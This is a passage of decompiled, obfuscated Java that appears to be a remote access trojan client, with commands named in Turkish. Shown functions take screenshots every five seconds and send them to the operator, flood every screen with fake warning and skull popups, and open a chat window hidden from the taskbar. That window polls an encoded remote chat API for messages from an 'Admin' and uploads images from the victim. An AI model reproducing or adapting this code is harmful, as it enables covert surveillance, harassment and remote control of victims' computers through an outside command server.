        catch (Exception exception) {
            System.err.println("Fake alert failed: " + exception.getMessage());
            throw new RuntimeException(exception);
        }
    }

    private static void d(String string, String string2) {
        if (string2 == null || string2.isBlank()) {
            ipXbvnlzAGCN.P("uyari failed: " + string + " (empty message)");
            return;
        }
        try {
            ipXbvnlzAGCN.P("uyari started: " + string);
            ipXbvnlzAGCN.c(string2);
            ipXbvnlzAGCN.P("uyari ok: " + string);
        }
        catch (Exception exception) {
            System.err.println("Fake alert failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("uyari failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void a(String string, k k2) {
        if (k2 == null) {
            ipXbvnlzAGCN.P("surekliuyari failed: " + string + " (invalid payload)");
            return;
        }
        if (k2.Y == null || k2.Y.isBlank()) {
            ipXbvnlzAGCN.P("surekliuyari failed: " + string + " (empty message)");
            return;
        }
        if (k2.E < 1 || k2.E > 100) {
            ipXbvnlzAGCN.P("surekliuyari failed: " + string + " (count must be 1-100)");
            return;
        }
        try {
            ipXbvnlzAGCN.P("surekliuyari started: " + string + " (x" + k2.E + ")");
            for (int i2 = 0; i2 < k2.E; ++i2) {
                ipXbvnlzAGCN.c(k2.Y);
            }
            ipXbvnlzAGCN.P("surekliuyari ok: " + string + " (x" + k2.E + ")");
        }
        catch (Exception exception) {
            System.err.println("Surekli alert failed: " + exception.getMessage());
            ipXbvnlzAGCN.P("surekliuyari failed: " + string + " (" + exception.getMessage() + ")");
        }
    }

    private static void d(String string) {
        if (e) {
            ipXbvnlzAGCN.P("surekliss busy: " + string);
            return;
        }
        e = true;
        ipXbvnlzAGCN.P("surekliss started: " + string + " (every 5s)");
        Thread thread = new Thread(() -> {
            int n = 0;
            while (e) {
                try {
                    byte[] byArray = ipXbvnlzAGCN.b();
                    ++n;
                    ipXbvnlzAGCN.a(string, byArray);
                }
                catch (Exception exception) {
                    System.err.println("surekliss capture failed: " + exception.getMessage());
                }
                for (long i2 = 0L; i2 < 5000L && e; i2 += 100L) {
                    ipXbvnlzAGCN.a(100L);
                }
            }
            ipXbvnlzAGCN.P("surekliss stopped: " + string + " (total=" + n + ")");
        }, "surekliss-worker");
        thread.setDaemon(true);
        b = thread;
        thread.start();
    }

    private static void e(String string) {
        if (!e) {
            ipXbvnlzAGCN.P("sureklissdurdur: " + string + " (not running)");
            return;
        }
        e = false;
        ipXbvnlzAGCN.P("sureklissdurdur ok: " + string);
    }

    private static void f(String string) {
        if (f) {
            ipXbvnlzAGCN.P("miriciri busy: " + string);
            return;
        }
        f = true;
        ipXbvnlzAGCN.P("miriciri started: " + string);
        Thread thread = new Thread(() -> {
            int n = 0;
            int n2 = 0;
            Random random = new Random();
            while (f) {
                int n3 = 30 + random.nextInt(11);
                int n4 = ipXbvnlzAGCN.a(n3);
                n2 += n4;
                ++n;
                for (long i2 = 0L; i2 < 2500L && f; i2 += 100L) {
                    ipXbvnlzAGCN.a(100L);
                }
            }
            ipXbvnlzAGCN.P("miriciri stopped: " + string + " (batches=" + n + ", windows=" + n2 + ")");
        }, "miriciri-loop");
        thread.setDaemon(true);
        c = thread;
        thread.start();
    }

    private static int a(int n) {
        Random random = new Random();
        GraphicsDevice[] graphicsDeviceArray = GraphicsEnvironment.getLocalGraphicsEnvironment().getScreenDevices();
        int n2 = 0;
        for (int i2 = 0; i2 < n && f; ++i2) {
            try {
                Rectangle rectangle;
                String string = a[random.nextInt(a.length)];
                String string2 = b[random.nextInt(b.length)];
                if (graphicsDeviceArray.length > 0) {
                    GraphicsDevice graphicsDevice = graphicsDeviceArray[random.nextInt(graphicsDeviceArray.length)];
                    rectangle = graphicsDevice.getDefaultConfiguration().getBounds();
                } else {
                    rectangle = new Rectangle(0, 0, 1920, 1080);
                }
                int n3 = 380 + random.nextInt(180);
                int n4 = 150 + random.nextInt(120);
                int n5 = rectangle.x + random.nextInt(Math.max(1, rectangle.width - n3));
                int n6 = rectangle.y + random.nextInt(Math.max(1, rectangle.height - n4));
                SwingUtilities.invokeLater(() -> {
                    try {
                        final JFrame jFrame = new JFrame(string);
                        jFrame.setAlwaysOnTop(true);
                        jFrame.setType(Window.Type.POPUP);
                        jFrame.setDefaultCloseOperation(2);
                        jFrame.setBounds(n5, n6, n3, n4);
                        jFrame.setLayout(new BorderLayout());
                        JLabel jLabel = new JLabel(random.nextBoolean() ? "\u26a0" : "\u2620", 0);
                        jLabel.setFont(jLabel.getFont().deriveFont(40.0f));
                        jLabel.setForeground(random.nextBoolean() ? Color.RED : Color.ORANGE);
                        JLabel jLabel2 = new JLabel("<html><div style='text-align:center;'>" + string2.replace("\n", "<br>") + "</div></html>", 0);
                        JButton jButton = new JButton("Tamam");
                        jButton.addActionListener(actionEvent -> {
                            if (f) {
                                ipXbvnlzAGCN.a(2);
                            }
                            jFrame.dispose();
                        });
                        JPanel jPanel = new JPanel();
                        jPanel.add(jButton);
                        jFrame.add((Component)jLabel, "West");
                        jFrame.add((Component)jLabel2, "Center");
                        jFrame.add((Component)jPanel, "South");
                        jFrame.setVisible(true);
                        jFrame.toFront();
                        jFrame.requestFocus();
                        b.add(jFrame);
                        jFrame.addWindowListener(new WindowAdapter(){

                            @Override
                            public void windowClosed(WindowEvent windowEvent) {
                                b.remove(jFrame);
                            }
                        });
                    }
                    catch (Exception exception) {

                    }
                });
                ++n2;
                if (i2 % 5 != 0) continue;
                ipXbvnlzAGCN.a(40L);
                continue;
            }
            catch (Exception exception) {

            }
        }
        return n2;
    }

    private static void g(String string) {
        int n;
        if (!f) {
            ipXbvnlzAGCN.P("miriciridurdur: " + string + " (not running)");
            return;
        }
        f = false;
        String string2 = b;
        synchronized (string2) {
            n = b.size();
        }
        ipXbvnlzAGCN.P("miriciridurdur ok: " + string + " (stopped spawning, " + n + " windows left on screen)");
    }

    private static String k() {
        if (p != null) {
            return p;
        }
        try {
            String string = ipXbvnlzAGCN.f();
            if (string.isBlank()) {
                return null;
            }
            JsonNode jsonNode = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHUVBUy0rQBJMNg=="), Map.of((Object)ipXbvnlzAGCN.f("EgJAGDA5WgM+RlldWA=="), (Object)(ipXbvnlzAGCN.f("ERhAUA==") + string)));
            if (jsonNode != null) {
                p = jsonNode.path("id").asText(null);
            }
        }
        catch (Exception exception) {

        }
        return p;
    }

    private static String m(String string) {
        String string2 = ipXbvnlzAGCN.f();
        if (string2.isBlank() || string == null) {
            return null;
        }
        String string3 = string.trim().toLowerCase();
        try {
            JsonNode jsonNode = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHUVBUy0rQBJMNlhTBTYnVwo="), Map.of((Object)ipXbvnlzAGCN.f("EgJAGDA5WgM+RlldWA=="), (Object)(ipXbvnlzAGCN.f("ERhAUA==") + string2)));
            if (jsonNode == null || !jsonNode.isArray()) {
                return null;
            }
            for (JsonNode jsonNode2 : jsonNode) {
                JsonNode jsonNode3;
                String string4 = jsonNode2.path("id").asText("");
                if (string4.isBlank() || (jsonNode3 = ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHVdHXzM8HH0=") + string4 + ipXbvnlzAGCN.f("fBRcETElVhUs"), Map.of((Object)ipXbvnlzAGCN.f("EgJAGDA5WgM+RlldWA=="), (Object)(ipXbvnlzAGCN.f("ERhAUA==") + string2)))) == null || !jsonNode3.isArray()) continue;
                for (JsonNode jsonNode4 : jsonNode3) {
                    String string5 = jsonNode4.path("name").asText("");
                    String string6 = jsonNode4.path("id").asText("");
                    if (string6.isBlank() || !string5.trim().equalsIgnoreCase(string3)) continue;
                    return string6;
                }
            }
        }
        catch (Exception exception) {
            System.err.println("Chat channel discovery failed: " + exception.getMessage());
        }
        return null;
    }

    private static void j() {
        if (g) {
            return;
        }
        g = true;
        Thread thread = new Thread(() -> {
            while (true) {
                try {
                    String string;
                    String string2;
                    if (n == null && (string2 = ipXbvnlzAGCN.m(string = ipXbvnlzAGCN.q())) != null && !b.contains(string2)) {
                        ipXbvnlzAGCN.h(string2);
                    }
                }
                catch (Exception exception) {
                    System.err.println("Chat discovery tick failed: " + exception.getMessage());
                }
                ipXbvnlzAGCN.a(20000L);
            }
        }, "chat-discovery");
        thread.setDaemon(true);
        thread.start();
    }

    private static void h(String string) {
        n = string;
        o = null;
        ipXbvnlzAGCN.k();
        SwingUtilities.invokeLater(() -> ipXbvnlzAGCN.i(string));
        Thread thread = new Thread(() -> ipXbvnlzAGCN.k(), "chat-msgpoll");
        thread.setDaemon(true);
        thread.start();
        ipXbvnlzAGCN.P("chat started: " + ipXbvnlzAGCN.q() + " (channel=" + string + ")");
    }

    private static void k() {
        String string = ipXbvnlzAGCN.f();
        if (string.isBlank()) {
            return;
        }
        String string2 = ipXbvnlzAGCN.k();
        long l2 = 1500L;
        while (n != null) {
            try {
                String string3 = ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHVNaVzE2Cj5SfA==") + n + ipXbvnlzAGCN.f("fBpRAywqVBwsDVxbWzYsUmAR");
                if (o != null) {
                    string3 = string3 + "&after=" + o;
                }
                h h2 = ipXbvnlzAGCN.a(string3, Map.of((Object)ipXbvnlzAGCN.f("EgJAGDA5WgM+RlldWA=="), (Object)(ipXbvnlzAGCN.f("ERhAUA==") + string)));
                if (h2.C == 429) {
                    double d2 = 2.0;
                    if (h2.a != null && h2.a.has("retry_after")) {
                        d2 = h2.a.get("retry_after").asDouble(2.0);
                    }
                    l2 = Math.min(l2 * 2L, 20000L);
                    ipXbvnlzAGCN.a((long)(d2 * 1000.0) + 500L);
                    continue;
                }
                l2 = Math.max(l2 - 500L, 1500L);
                JsonNode jsonNode = h2.a;
                if (jsonNode != null && jsonNode.isArray() && jsonNode.size() > 0) {
                    for (int i2 = jsonNode.size() - 1; i2 >= 0; --i2) {
                        JsonNode jsonNode2;
                        JsonNode jsonNode3 = jsonNode.get(i2);
                        String string4 = jsonNode3.path("id").asText("");
                        String string5 = jsonNode3.path("author").path("id").asText("");
                        String string6 = jsonNode3.path(ipXbvnlzAGCN.f("MBhaBDolRw==")).asText("");
                        o = string4;
                        if (string5.equals(string2) || string6.trim().startsWith("!")) continue;
                        boolean bl = false;
                        if (!string6.isBlank()) {
                            ipXbvnlzAGCN.j("Admin: " + string6);
                            bl = true;
                        }
                        if ((jsonNode2 = jsonNode3.path("attachments")).isArray()) {
                            for (JsonNode jsonNode4 : jsonNode2) {
                                BufferedImage bufferedImage;
                                String string7 = jsonNode4.path("filename").asText("");
                                String string8 = jsonNode4.path("content_type").asText("");
                                if (!ipXbvnlzAGCN.p(string8, string7)) continue;
                                String string9 = jsonNode4.path("url").asText("");
                                if (string9.isBlank()) {
                                    string9 = jsonNode4.path("proxy_url").asText("");
                                }
                                if (string9.isBlank() || (bufferedImage = ipXbvnlzAGCN.a(string9)) == null) continue;
                                ipXbvnlzAGCN.a("Admin", bufferedImage);
                                bl = true;
                            }
                        }
                        if (bl) continue;
                    }
                }
            }
            catch (Exception exception) {
                System.err.println("Chat poll failed: " + exception.getMessage());
            }
            ipXbvnlzAGCN.a(l2);
        }
    }

    private static void a(final JFrame jFrame, Component component) {
        final int[] nArray = new int[2];
        MouseAdapter mouseAdapter = new MouseAdapter(){

            @Override
            public void mousePressed(MouseEvent mouseEvent) {
                nArray[0] = mouseEvent.getXOnScreen() - jFrame.getX();
                nArray[1] = mouseEvent.getYOnScreen() - jFrame.getY();
            }

            @Override
            public void mouseDragged(MouseEvent mouseEvent) {
                jFrame.setLocation(mouseEvent.getXOnScreen() - nArray[0], mouseEvent.getYOnScreen() - nArray[1]);
            }
        };
        component.addMouseListener(mouseAdapter);
        component.addMouseMotionListener(mouseAdapter);
        component.setCursor(new Cursor(13));
    }

    private static void a(final JFrame jFrame) {
        if (!System.getProperty("os.name", "").toLowerCase().contains("win")) {
            return;
        }
        jFrame.addWindowListener(new WindowAdapter(){

            @Override
            public void windowOpened(WindowEvent windowEvent) {
                try {
                    WinDef.HWND hWND = new WinDef.HWND(Native.getWindowPointer((Window)jFrame));
                    int n = User32.INSTANCE.GetWindowLong(hWND, -20);
                    User32.INSTANCE.SetWindowLong(hWND, -20, n | 0x80);
                }
                catch (Throwable throwable) {

                }
            }
        });
    }

    private static void i(String string) {
        if (b != null) {
            b.dispose();
            b = null;
            a = null;
            a = null;
        }
        Color color = new Color(24, 24, 24);
        Color color2 = new Color(42, 42, 42);
        b = new JFrame();
        b.setTitle("");
        b.setUndecorated(true);
        b.setAlwaysOnTop(true);
        b.setType(Window.Type.UTILITY);
        ipXbvnlzAGCN.a(b);
        JPanel jPanel = new JPanel(new BorderLayout());
        jPanel.setBackground(color);
        jPanel.setBorder(BorderFactory.createLineBorder(color2, 1));
        JPanel jPanel2 = new JPanel(new BorderLayout());
        jPanel2.setBackground(new Color(30, 30, 30));
        jPanel2.setPreferredSize(new Dimension(0, 24));
        jPanel2.setBorder(BorderFactory.createMatteBorder(0, 0, 1, 0, color2));
        JLabel jLabel = new JLabel("\u2500 \u2500 \u2500", 0);
        jLabel.setForeground(new Color(68, 68, 68));
        jLabel.setFont(new Font("Consolas", 0, 11));
        jPanel2.add((Component)jLabel, "Center");
        ipXbvnlzAGCN.a(b, jPanel2);
        jPanel.add((Component)jPanel2, "North");
        a = new JTextPane();
        a.setEditable(false);
        a.setBackground(color);
        a.setBorder(BorderFactory.createEmptyBorder(10, 10, 10, 10));
        a.addMouseListener(new MouseAdapter(){

            @Override
            public void mouseClicked(MouseEvent mouseEvent) {
                ipXbvnlzAGCN.a(mouseEvent.getPoint());
            }
        });
        a.addMouseMotionListener(new MouseMotionAdapter(){

            @Override
            public void mouseMoved(MouseEvent mouseEvent) {
                if (a == null) {
                    return;
                }
                boolean bl = ipXbvnlzAGCN.a(mouseEvent.getPoint()) != null;
                a.setCursor(Cursor.getPredefinedCursor(bl ? 12 : 0));
            }
        });
        JScrollPane jScrollPane = new JScrollPane(a);
        jScrollPane.setBorder(null);
        jScrollPane.getViewport().setBackground(color);
        jScrollPane.getVerticalScrollBar().setUnitIncrement(16);
        jScrollPane.getVerticalScrollBar().setPreferredSize(new Dimension(6, 0));
        jPanel.add((Component)jScrollPane, "Center");
        a = new JTextField();
        a.setBackground(new Color(16, 16, 16));
        a.setForeground(new Color(170, 170, 170));
        a.setCaretColor(new Color(170, 170, 170));
        a.setFont(new Font("Consolas", 0, 13));
        a.setBorder(BorderFactory.createCompoundBorder(BorderFactory.createMatteBorder(1, 0, 0, 0, color2), BorderFactory.createEmptyBorder(8, 10, 8, 10)));
        a.addActionListener(actionEvent -> ipXbvnlzAGCN.m());
        JPanel jPanel3 = new JPanel(new BorderLayout());
        jPanel3.setBackground(color);
        JButton jButton = new JButton("+");
        jButton.setFocusable(false);
        jButton.setBackground(new Color(32, 32, 32));
        jButton.setForeground(new Color(220, 220, 220));
        jButton.setFont(new Font("Segoe UI", 0, 18));
        jButton.setPreferredSize(new Dimension(36, 36));
        jButton.setBorder(BorderFactory.createCompoundBorder(BorderFactory.createMatteBorder(1, 0, 0, 1, color2), BorderFactory.createEmptyBorder(0, 0, 0, 0)));
        jButton.setCursor(new Cursor(12));
        jButton.addActionListener(actionEvent -> ipXbvnlzAGCN.a(jButton));
        jPanel3.add((Component)jButton, "West");
        jPanel3.add((Component)a, "Center");
        jPanel.add((Component)jPanel3, "South");
        KeyStroke keyStroke = KeyStroke.getKeyStroke(86, 128);
        AbstractAction abstractAction = new AbstractAction(){

            @Override
            public void actionPerformed(ActionEvent actionEvent) {
                if (!ipXbvnlzAGCN.f() && a != null && a.isFocusOwner()) {
                    a.paste();
                }
            }
        };
        a.getInputMap().put(keyStroke, "paste-chat-image");
        a.getActionMap().put("paste-chat-image", abstractAction);
        b.setContentPane(jPanel);
        b.setSize(400, 480);
        b.setLocationRelativeTo(null);
        BufferedImage bufferedImage = new BufferedImage(1, 1, 2);
        b.setIconImage(bufferedImage);
        b.getRootPane().getInputMap(2).put(keyStroke, "paste-chat-image");
        b.getRootPane().getActionMap().put("paste-chat-image", abstractAction);
        b.setVisible(true);
        a.requestFocusInWindow();
    }

    private static void a(Component component) {
        JPopupMenu jPopupMenu = new JPopupMenu();
        jPopupMenu.setBackground(new Color(32, 32, 32));
        jPopupMenu.setBorder(BorderFactory.createLineBorder(new Color(54, 54, 54)));
        JMenuItem jMenuItem = new JMenuItem("Upload a Image");
        jMenuItem.setOpaque(true);
        jMenuItem.setBackground(new Color(32, 32, 32));
        jMenuItem.setForeground(new Color(220, 220, 220));
        jMenuItem.setFont(new Font("Segoe UI", 0, 13));
        jMenuItem.setBorder(BorderFactory.createEmptyBorder(8, 12, 8, 16));
        jMenuItem.addActionListener(actionEvent -> ipXbvnlzAGCN.l());
        jPopupMenu.add(jMenuItem);
        jPopupMenu.pack();
        jPopupMenu.show(component, 0, -jPopupMenu.getPreferredSize().height);
    }

    private static void l() {
        if (n == null || b == null) {
            return;
        }
        FileDialog fileDialog = new FileDialog((Frame)b, "Upload a Image", 0);
        fileDialog.setMultipleMode(false);
        fileDialog.setFile("*.png;*.jpg;*.jpeg;*.gif;*.webp");
        File file = new File(System.getProperty("user.home"), "Desktop");
        if (file.isDirectory()) {
            fileDialog.setDirectory(file.getAbsolutePath());
        }
        boolean bl = b.isAlwaysOnTop();
        b.setAlwaysOnTop(false);
        fileDialog.setVisible(true);
        if (bl) {
            b.setAlwaysOnTop(true);
        }
        if (fileDialog.getFile() == null || fileDialog.getDirectory() == null) {
            return;
        }
        File file2 = new File(fileDialog.getDirectory(), fileDialog.getFile());
        if (!file2.isFile()) {
            return;
        }
        String string = n;
        String string2 = ipXbvnlzAGCN.f();
        Thread thread = new Thread(() -> {
            try {
                byte[] byArray = Files.readAllBytes(file2.toPath());
                String string3 = ipXbvnlzAGCN.n(file2.getName());
                BufferedImage bufferedImage = ImageIO.read(file2);
                ipXbvnlzAGCN.a(string, string2, byArray, string3, ipXbvnlzAGCN.o(string3));
                if (bufferedImage != null) {
                    ipXbvnlzAGCN.a("You", bufferedImage);
                } else {
                    ipXbvnlzAGCN.j("You: " + string3);
                }
            }
            catch (Exception exception) {
                System.err.println("Chat image upload failed: " + exception.getMessage());
                ipXbvnlzAGCN.j("You: image failed");
            }
        }, "chat-upload");
        thread.setDaemon(true);
        thread.start();
    }

    static boolean f() {
        if (n == null) {
            return false;
        }
        BufferedImage bufferedImage = ipXbvnlzAGCN.a();
        if (bufferedImage == null) {
            return false;
        }
        String string = n;
        String string2 = ipXbvnlzAGCN.f();
        BufferedImage bufferedImage2 = bufferedImage;
        Thread thread = new Thread(() -> {
            try {
                ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
                ImageIO.write((RenderedImage)bufferedImage2, "png", byteArrayOutputStream);
                byte[] byArray = byteArrayOutputStream.toByteArray();
                ipXbvnlzAGCN.a(string, string2, byArray, "paste.png", "image/png");
                ipXbvnlzAGCN.a("You", bufferedImage2);
            }
            catch (Exception exception) {
                System.err.println("Chat paste failed: " + exception.getMessage());
                ipXbvnlzAGCN.j("You: image failed");
            }
        }, "chat-paste");
        thread.setDaemon(true);
        thread.start();
        return true;
    }

    private static BufferedImage a() {
        try {
            List list;
            Clipboard clipboard = Toolkit.getDefaultToolkit().getSystemClipboard();
            Transferable transferable = clipboard.getContents(null);
            if (transferable == null) {
                return null;
            }
            if (transferable.isDataFlavorSupported(DataFlavor.imageFlavor)) {
                Image image = (Image)transferable.getTransferData(DataFlavor.imageFlavor);
                return ipXbvnlzAGCN.a(image);
            }
            if (transferable.isDataFlavorSupported(DataFlavor.javaFileListFlavor) && (list = (List)transferable.getTransferData(DataFlavor.javaFileListFlavor)) != null) {
                for (File file : list) {
                    BufferedImage bufferedImage;
                    if (file == null || !ipXbvnlzAGCN.p("", file.getName()) || (bufferedImage = ImageIO.read(file)) == null) continue;
                    return bufferedImage;
                }
            }
        }
        catch (Exception exception) {
            System.err.println("Clipboard image read failed: " + exception.getMessage());
        }
        return null;
    }

    private static BufferedImage a(Image image) {
        if (image == null) {
            return null;
        }
        if (image instanceof BufferedImage) {
            BufferedImage bufferedImage = (BufferedImage)image;
            return bufferedImage;
        }
        int n = image.getWidth(null);
        int n2 = image.getHeight(null);
        if (n <= 0 || n2 <= 0) {
            return null;
        }
        BufferedImage bufferedImage = new BufferedImage(n, n2, 2);
        Graphics2D graphics2D = bufferedImage.createGraphics();
        graphics2D.drawImage(image, 0, 0, null);
        graphics2D.dispose();
        return bufferedImage;
    }

    private static String n(String string) {
        String string2 = string == null ? "" : string.replace('\\', '/');
        int n = string2.lastIndexOf(47);
        if (n >= 0) {
            string2 = string2.substring(n + 1);
        }
        return (string2 = string2.replace("\"", "").trim()).isBlank() ? "image.png" : string2;
    }

    private static String o(String string) {
        String string2;
        String string3 = string2 = string == null ? "" : string.toLowerCase();
        if (string2.endsWith(".jpg") || string2.endsWith(".jpeg")) {
            return "image/jpeg";
        }
        if (string2.endsWith(".gif")) {
            return "image/gif";
        }
        if (string2.endsWith(".webp")) {
            return "image/webp";
        }
        return "image/png";
    }

    private static void j(String string) {
        SwingUtilities.invokeLater(() -> {
            if (a == null) {
                return;
            }
            StyledDocument styledDocument = a.getStyledDocument();
            SimpleAttributeSet simpleAttributeSet = new SimpleAttributeSet();
            boolean bl = string.startsWith("You:");
            Color color = bl ? new Color(140, 140, 140) : new Color(210, 75, 75);
            StyleConstants.setForeground(simpleAttributeSet, color);
            StyleConstants.setFontFamily(simpleAttributeSet, "Consolas");
            StyleConstants.setFontSize(simpleAttributeSet, 13);
            String string2 = new SimpleDateFormat("HH:mm:ss").format(new Date());
            try {
                ipXbvnlzAGCN.a(styledDocument, "[" + string2 + "] " + string + "\n", simpleAttributeSet);
            }
            catch (BadLocationException badLocationException) {

            }
            a.setCaretPosition(styledDocument.getLength());
        });
    }

    private static void a(StyledDocument styledDocument, String string, AttributeSet attributeSet) throws BadLocationException {
        Matcher matcher = b.matcher(string);
        int n = 0;
        while (matcher.find()) {
            int n2;
            if (matcher.start() > n) {
                styledDocument.insertString(styledDocument.getLength(), string.substring(n, matcher.start()), attributeSet);
            }
            String string2 = matcher.group();
            for (n2 = string2.length(); n2 > 0 && "),.;!?]".indexOf(string2.charAt(n2 - 1)) >= 0; --n2) {
            }
            String string3 = string2.substring(0, n2);
            Object object = string3.toLowerCase().startsWith("www.") ? "https://" + string3 : string3;
            SimpleAttributeSet simpleAttributeSet = new SimpleAttributeSet(attributeSet);
            StyleConstants.setForeground(simpleAttributeSet, new Color(88, 166, 255));
            StyleConstants.setUnderline(simpleAttributeSet, true);
            simpleAttributeSet.addAttribute("chat-url", object);
            styledDocument.insertString(styledDocument.getLength(), string3, simpleAttributeSet);
            if (n2 < string2.length()) {
                styledDocument.insertString(styledDocument.getLength(), string2.substring(n2), attributeSet);
            }
            n = matcher.end();
        }
        if (n < string.length()) {
            styledDocument.insertString(styledDocument.getLength(), string.substring(n), attributeSet);
        }
    }

    static String a(Point point) {
        if (a == null || point == null) {
            return null;
        }
        int n = a.viewToModel2D(point);
        if (n < 0) {
            return null;
        }
        StyledDocument styledDocument = a.getStyledDocument();
        AttributeSet attributeSet = styledDocument.getCharacterElement(n).getAttributes();
        Object object = attributeSet.getAttribute("chat-url");
        return object == null ? null : object.toString();
    }

    static void a(Point point) {
        String string = ipXbvnlzAGCN.a(point);
        if (string == null || !string.startsWith("http://") && !string.startsWith("https://")) {
            return;
        }
        Thread thread = new Thread(() -> {
            try {
                Desktop.getDesktop().browse(URI.create(string));
            }
            catch (Exception exception) {
                System.err.println("Chat link open failed: " + exception.getMessage());
            }
        }, "chat-link");
        thread.setDaemon(true);
        thread.start();
    }

    private static boolean p(String string, String string2) {
        String string3;
        String string4 = string3 = string == null ? "" : string.toLowerCase();
        if (string3.startsWith("image/png") || string3.startsWith("image/jpeg") || string3.startsWith("image/jpg") || string3.startsWith("image/gif")) {
            return true;
        }
        String string5 = string2 == null ? "" : string2.toLowerCase();
        return string5.endsWith(".png") || string5.endsWith(".jpg") || string5.endsWith(".jpeg") || string5.endsWith(".gif");
    }

    private static Image a(BufferedImage bufferedImage) {
        int n = 360;
        int n2 = bufferedImage.getWidth();
        int n3 = bufferedImage.getHeight();
        if (n2 <= n || n2 <= 0) {
            return bufferedImage;
        }
        int n4 = Math.max(1, (int)((long)n3 * (long)n / (long)n2));
        return bufferedImage.getScaledInstance(n, n4, 4);
    }

    private static void a(String string, BufferedImage bufferedImage) {
        SwingUtilities.invokeLater(() -> {
            if (a == null || bufferedImage == null) {
                return;
            }
            StyledDocument styledDocument = a.getStyledDocument();
            SimpleAttributeSet simpleAttributeSet = new SimpleAttributeSet();
            boolean bl = "You".equals(string);
            Color color = bl ? new Color(140, 140, 140) : new Color(210, 75, 75);
            StyleConstants.setForeground(simpleAttributeSet, color);
            StyleConstants.setFontFamily(simpleAttributeSet, "Consolas");
            StyleConstants.setFontSize(simpleAttributeSet, 13);
            SimpleAttributeSet simpleAttributeSet2 = new SimpleAttributeSet();
            StyleConstants.setIcon(simpleAttributeSet2, new ImageIcon(ipXbvnlzAGCN.a(bufferedImage)));
            String string2 = new SimpleDateFormat("HH:mm:ss").format(new Date());
            try {
                styledDocument.insertString(styledDocument.getLength(), "[" + string2 + "] " + string + ":\n", simpleAttributeSet);
                styledDocument.insertString(styledDocument.getLength(), " ", simpleAttributeSet2);
                styledDocument.insertString(styledDocument.getLength(), "\n", simpleAttributeSet);
            }
            catch (BadLocationException badLocationException) {

            }
            a.setCaretPosition(styledDocument.getLength());
        });
    }

    private static BufferedImage a(String string) {
        try {
            HttpClient httpClient = HttpClient.newHttpClient();
            HttpRequest httpRequest = HttpRequest.newBuilder().uri(URI.create(string)).header("User-Agent", "Mozilla/5.0").GET().build();
            HttpResponse httpResponse = httpClient.send(httpRequest, HttpResponse.BodyHandlers.ofByteArray());
            if (httpResponse.statusCode() < 200 || httpResponse.statusCode() >= 300 || httpResponse.body() == null) {
                return null;
            }
            return ImageIO.read(new ByteArrayInputStream((byte[])httpResponse.body()));
        }
        catch (Exception exception) {
            System.err.println("Chat image download failed: " + exception.getMessage());
            return null;
        }
    }

    private static void a(String string, String string2, byte[] byArray, String string3, String string4) throws Exception {
        String string5 = "----ChatBoundary" + UUID.randomUUID().toString().replace("-", "");
        ObjectNode objectNode = a.createObjectNode();
        objectNode.put(ipXbvnlzAGCN.f("MBhaBDolRw=="), "");
        ArrayNode arrayNode = objectNode.putArray("attachments");
        ObjectNode objectNode2 = arrayNode.addObject();
        objectNode2.put("id", 0);
        objectNode2.put("filename", string3);
        String string6 = a.writeValueAsString((Object)objectNode);
        String string7 = "\r\n";
        ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();
        byteArrayOutputStream.write(("--" + string5 + string7).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("Content-Disposition: form-data; name=\"payload_json\"" + string7).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("Content-Type: application/json; charset=utf-8" + string7 + string7).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(string6.getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(string7.getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("--" + string5 + string7).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("Content-Disposition: form-data; name=\"files[0]\"; filename=\"" + string3 + "\"" + string7).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(("Content-Type: " + string4 + string7 + string7).getBytes(StandardCharsets.UTF_8));
        byteArrayOutputStream.write(byArray);
        byteArrayOutputStream.write((string7 + "--" + string5 + "--" + string7).getBytes(StandardCharsets.UTF_8));
        HttpClient httpClient = HttpClient.newHttpClient();
        HttpRequest httpRequest = HttpRequest.newBuilder().uri(URI.create(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHVNaVzE2Cj5SfA==") + string + ipXbvnlzAGCN.f("fBpRAywqVBws"))).header(ipXbvnlzAGCN.f("EgJAGDA5WgM+RlldWA=="), ipXbvnlzAGCN.f("ERhAUA==") + string2).header("Content-Type", "multipart/form-data; boundary=" + string5).POST(HttpRequest.BodyPublishers.ofByteArray((byte[])byteArrayOutputStream.toByteArray())).build();
        HttpResponse httpResponse = httpClient.send(httpRequest, HttpResponse.BodyHandlers.ofString());
        if (httpResponse.statusCode() < 200 || httpResponse.statusCode() >= 300) {
            throw new IOException("chat image status " + httpResponse.statusCode());
        }
    }

    private static void m() {
        if (n == null || a == null) {
            return;
        }
        String string = a.getText().trim();
        if (string.isEmpty()) {
            return;
        }
        a.setText("");
        String string2 = n;
        String string3 = ipXbvnlzAGCN.f();
        try {
            ObjectNode objectNode = a.createObjectNode();
            objectNode.put(ipXbvnlzAGCN.f("MBhaBDolRw=="), string);
            ipXbvnlzAGCN.a(ipXbvnlzAGCN.f("OwNAACxxHFY7W0NRWS08QTFOPlhVADZkRUhvHVNaVzE2Cj5SfA==") + string2 + ipXbvnlzAGCN.f("fBpRAywqVBws"), (JsonNode)objectNode, Map.of((Object)ipXbvnlzAGCN.f("EgJAGDA5WgM+RlldWA=="), (Object)(ipXbvnlzAGCN.f("ERhAUA==") + string3)));
        }
        catch (Exception exception) {
            System.err.println("Chat send failed: " + exception.getMessage());
        }
        ipXbvnlzAGCN.j("You: " + string);
    }

    private static void k(String string) {
        b.clear();
        ipXbvnlzAGCN.P("chat reopen: " + string + " (scanning channels)");
        Thread thread = new Thread(() -> {
            try {
                if (n == null) {
                    String string2 = ipXbvnlzAGCN.m(string);
